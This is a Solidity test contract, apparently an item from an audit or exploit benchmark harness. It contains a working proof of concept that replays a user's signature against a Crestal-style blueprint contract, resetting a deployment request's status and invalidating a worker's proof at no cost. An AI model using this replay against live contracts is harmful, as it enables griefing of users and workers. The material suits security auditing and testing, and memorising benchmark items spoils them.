// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_391_L07_r1 is ExhibitHarness {
    address internal constant WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
    uint256 internal constant VICTIM_PK = 0xA11CE;
    bytes32 internal constant PID = bytes32(uint256(0x1234));
    string internal constant CFG = "updated-config-base64";
    string internal constant SERVER = "app.crestal.network";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address victim = vm.addr(VICTIM_PK);
        address attacker = vm.addr(0xB0B);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setupPayment();
        bytes32 requestID = _createAgent(victim);
        _submitProof(requestID, "proof-1");

        bytes memory sig = _sign();
        // legitimate first use by the victim: GeneratedProof -> Pickup
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), PID, requestID, CFG, sig);
        assertEq(_status(requestID), uint8(2), "first update should reset to Pickup");

        // worker submits a fresh proof -> GeneratedProof
        _submitProof(requestID, "proof-2");
        assertEq(_status(requestID), uint8(5), "worker proof should set GeneratedProof");

        // attacker replays the same signature at zero token cost
        uint256 balBefore = mockToken.balanceOf(victim);
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), PID, requestID, CFG, sig);
        uint256 balAfter = mockToken.balanceOf(victim);

        // zero-cost replay: no tokens moved, yet the worker's proof is invalidated
        assertEq(balAfter, balBefore, "zero-cost replay moved no tokens");
        assertEq(_status(requestID), uint8(2), "replay must reset status to Pickup");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);
    }

    function _createAgent(address victim) private returns (bytes32 requestID) {
        vm.prank(victim);
        requestID = blueprint.createAgentWithToken(PID, "proposal-base64", WORKER, "server-url", address(mockToken));
    }

    function _submitProof(bytes32 requestID, string memory proof) private {
        vm.prank(WORKER);
        blueprint.submitProofOfDeployment(PID, requestID, proof);
    }

    function _sign() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(PID, CFG, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function _status(bytes32 requestID) private view returns (uint8 st) {
        (bool ok, bytes memory ret) = address(blueprint).staticcall(
            abi.encodeWithSignature("requestDeploymentStatus(bytes32)", requestID)
        );
        require(ok, "status call failed");
        (st, ) = abi.decode(ret, (uint8, address));
    }
}
